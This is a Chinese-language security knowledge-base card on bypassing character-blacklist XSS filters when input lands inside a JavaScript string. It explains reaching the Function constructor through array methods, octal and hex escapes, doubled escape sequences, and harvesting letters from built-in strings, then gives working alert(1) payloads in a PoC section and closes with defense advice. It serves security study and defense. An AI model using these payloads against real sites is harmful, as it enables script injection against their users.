---
id: web-generic-xss-char-filter-constructor-function-escape-double-write-native-string
title: JS 字符黑名单下重建 alert/constructor：数组方法 constructor 取 Function、八进制/十六进制转义与双写、从内置字符串摘字符
type: scenario
domain: web
path: web/generic/xss
technique: char-filter-constructor-function-escape-double-write-native-string
tags:
- xss
- javascript
- filter-bypass
- char-blacklist
- constructor
- function-constructor
- hex-escape
- octal-escape
- jsfuck
- js-string-context
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1310
  verified_at: '2026-12-15T20:59:43+08:00'
  notes: 已对照原文 Skandia 2/3 与 K'Z'K 1/2/3 五题核对：数组方法 constructor 取 Function、八进制/十六进制转义、转义序列双写（p\\x6fx6fp 等）、从 NaN/undefined/function map() native code 与 ''+!1/''+{} 取字符拼 sort/constructor/alert，各 payload 与图 11/13/17/21/22/23/24 一致；无版本声明；无未验证点
url: /docs/web/generic/xss/web-generic-xss-char-filter-constructor-function-escape-double-write-native-string/
draft: false
kb_aliases:
- 元音过滤 XSS
- K'Z'K 构造
- upperCase 过滤 八进制
- 转义序列过滤 双写
- undefined NaN native code 取字符
- 数组方法 constructor 取 Function 链
- 无字母 JS 构造
- JSFuck 变体
---

## 一句话结论

反射点位于 `<script>` 内 JS 双引号字符串、前缀可被 `"` 闭合后，若过滤器只做字符/字母黑名单（如删除元音 `aeiouy`、过滤 `<>`、把输入整体 `toUpperCase()`、删除转义序列或 `{}!=<>\\`），仍可用 `[]['map']['constructor']('alert(1)')()` 一类表达式执行任意代码：数组方法名 → `.constructor` 取 Function 构造器；被过滤字母用 `\xHH`/八进制转义表示并利用“转义序列双写”绕过删除；连转义表全禁时，从内置字符串 `false`、`true`、`undefined`、`NaN`、`function map() { [native code] }` 切字符拼出 `sort`/`constructor`/`alert`。

## 原理

- **闭合前置上下文**：`return '<script>console.log("' + s + '");</script>';` 等把输入放进 JS 字符串，payload 以 `");` 开始闭合字符串与语句，结尾 `//`（或 `<!--`）注释原模板残余。
- **constructor 取 Function**：`[]` 是 Array 实例，`[]['map']`（或 `['sort']`，或箭头函数 `[]["pop"]` 等任意数组方法名）= Array.prototype 上的内置方法函数；其 `.constructor` 是 `Function` 构造器。`[]['map']['constructor']('alert(1)')()` 等价于 `Function('alert(1)')()` → 执行。
- **toUpperCase + 过滤 `<>` 场景**：字符串字面量里的字母会被整体转成大写（`alert`/`map` 变成 `ALERT` 无法执行），但八进制转义只用数字：`'\155\141\160'` 即 `"map"`，`'\141\154\145\162\164(1)'` 即 `"alert(1)"`，大小写变换对其无影响：
  `");[]['\155\141\160']['\143\157\156\163\164\162\165\143\164\157\162']('\141\154\145\162\164(1)')()//`
- **删元音 `aeiouy`（不区分大小写）场景**：用十六进制转义写掉含元音的字母：`a→\x61, e→\x65, i→\x69, o→\x6f, u→\x75, y→\x79`（转义序列本身不含元音）：
  `");[]["p\x6fp"]["c\x6fnstr\x75ct\x6fr"]('\x61l\x65rt(1)')()//`
- **元音 + 转义序列正则（如 `\\(x|u00)([46][159f]|[57]5)|1([04][15]|[15][17]|[26]5)`）同时删除场景**：把转义序列双写——`p\\x6fx6fp`：正则从第二个反斜杠起匹配 `\x6f` 并删掉，剩下第一个反斜杠与 `x6f` 组成合法转义 `\x6f` (`o`)：`…[]["p\\x6fx6fp"]["c\\x6fnstr\\x75x75ct\\x6fr"]('\\x61x61l\\x65x65rt(1)')()//`（多余字符被 JS 忽略/或构造等价串）。
- **元音 + `{}!=<>\\` 全禁场景**：转义渠道全封，改用运行时从内置字符串取被禁字母:
  - `(1+[][0]+[])[1]` → `"NaN"[1]` = `a`；`([][[]]+[])[0]` → `"undefined"[0]` = `u`；`([][[]]+[])[3]` = `e`；
  - `[]["m"+(1+[][0]+[])[1]+"p"]+[]` → `"function map() { [native code] }"`，取其 `[26]` 得 `o`；
  - 拼出 `"map"`、`"constructor"`、`"alert"` 后同前调用（见原文 26.3 长 payload）。
- **更短字符来源（`''+!1` 系）**：`''+!1`=`"false"`、`''+!0`=`"true"`、`''+{}`=`"[object Object]"`、`''+{}[0]`=`"undefined"`；`( ''+!1)[3]`=`s`、`(''+{})[1]`=`o`、`(''+!0)[1]`=`r`、`(''+!0)[0]`=`t`、`(''+{}[0])[1]`=`n`；由此拼 `sort`/`constructor`/`alert`（241 字符版本）。
- **为何成立**：过滤发生在 JS 源码文本层，而 JS 引擎在词法解析时先处理字符串转义再执行；`constructor` 属性沿原型链可访问到 Function，执行能力未受字符黑名单限制。

## 触发条件

- 用户输入被拼入 `<script>` 内 JS 字符串字面量（可用 `"` 闭合，或可借模板逃逸），无 HTML 实体/CSP 阻挡。
- 过滤器是字符级黑名单（元音、大小写转换、`<>`、括号、转义序列等），而非结构化校验/严格 CSP。
- 全局 JS 环境正常（Function 构造器可用，非 sandbox）。

## 利用步骤

1. 确定闭合前缀：`");` + payload + `//`（或 `<!--` 当 `/` 被转义）。
2. 按过滤集合选变体：
   - 仅大写化：`[]['\155\141\160']['\143\157\156\163\164\162\165\143\164\157\162']('\141\154\145\162\164(1)')()//`
   - 删元音：`[]["p\x6fp"]["c\x6fnstr\x75ct\x6fr"]('\x61l\x65rt(1)')()//`
   - 元音+转义序列：双写转义 `p\\x6fx6fp` 等
   - 元音+`{}!=<>\\`：用 `(1+[][0]+[])[1]` 等从 `NaN`/`undefined`/`function map(){[native code]}` 取字符拼串
3. 完整 payload 前缀 `");`、结尾 `//`，中间是 `[]["..."] ["..."] ("...")()` 调用结构。
4. 浏览器执行 Function('alert(1)')() → alert(1)。

## PoC

```js
// 大写 + 过滤 <>
");[]['\155\141\160']['\143\157\156\163\164\162\165\143\164\157\162']('\141\154\145\162\164(1)')()//

// 删元音
");[]["p\x6fp"]["c\x6fnstr\x75ct\x6fr"]('\x61l\x65rt(1)')()//

// 删元音 + 删转义序列（双写 \x 序列）
");[]["p\\x6fx6fp"]["c\\x6fnstr\\x75x75ct\\x6fr"]('\\x61x61l\\x65x65rt(1)')()//

// 删元音 + 删 {}!=<>\\ ：从 NaN / undefined / native code 取字符
");[]["m"+(1+[][0]+[])[1]+"p"]["c"+([]["m"+(1+[][0]+[])[1]+"p"]+[])[26]+"nstr"+([][[]]+[])[0]+"ct"+([]["m"+(1+[][0]+[])[1]+"p"]+[])[26]+"r"]((1+[][0]+[])[1]+"l"+([][[]]+[])[3]+"rt(1)")()//
```

## 变体与关联

- 相关既有卡：web-generic-xss-runtime-function-name-construction-vectors（属性名当变量、内置对象 `.constructor` 取 Function、方括号逗号表达式拼名）——本卡补充的是“字符集被黑名单/大小写化/转义序列过滤时的字符来源与双写绕过”。
- 字符串字面量还可被 JSON 转义/HTML 实体转义限制；无引号时可用模板字符串、正则字面量 `.source` 等。
- `[]['sort']`/`pop`/`map` 任选数组原型方法，均有 `constructor`。
- 更极端禁用所有符号时，另有 `location`/`name` 命名属性、标签模板等路线（既有 tagged-template 卡）。

## 检测与防御

- 不要把用户输入拼进 `<script>` 源码（用 `JSON.stringify` + `<`/`>` 转义 或更安全的数据属性/JSON 接口传参）。
- 过滤不能靠删字母/转义序列黑名单：这类做法无法覆盖运行时从内置字符串取字符；应做上下文输出编码 + 严格 CSP（禁 unsafe-inline / 仅 nonce 外部脚本）。
- 检测：反射参数中出现大量 `\xHH`/八进制转义、`constructor`、`[]` 链式属性访问等可作为规则线索（易绕过，仅辅助）。

